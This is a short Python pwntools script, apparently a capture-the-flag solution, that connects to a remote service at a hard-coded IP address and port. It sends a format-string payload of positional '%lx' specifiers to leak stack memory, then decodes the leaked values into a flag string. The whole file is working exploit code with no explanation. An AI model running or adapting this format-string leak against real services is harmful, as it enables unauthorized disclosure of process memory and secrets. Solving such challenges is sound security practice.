#!/usr/bin/env python3
from pwn import *

HOST = "136.115.87.65"
PORT = 31779

context.log_level = "info"

payload = b"%14$lx.%15$lx.%16$lx.%17$lx.%18$lx.%19$lx.%20$lx.%21$lx"

# Local:
# io = process("./main")

# Remote:
io = remote(HOST, PORT)

io.sendline(payload)

line = io.recvline(timeout=3).strip()
log.info(f"leak: {line!r}")

flag_bytes = b""

for part in line.split(b"."):
    if part in (b"", b"(nil)", b"nil"):
        value = 0
    else:
        value = int(part, 16)

    flag_bytes += value.to_bytes(8, "little")

flag = flag_bytes.split(b"\x00")[0]
print(flag.decode(errors="ignore"))

io.close()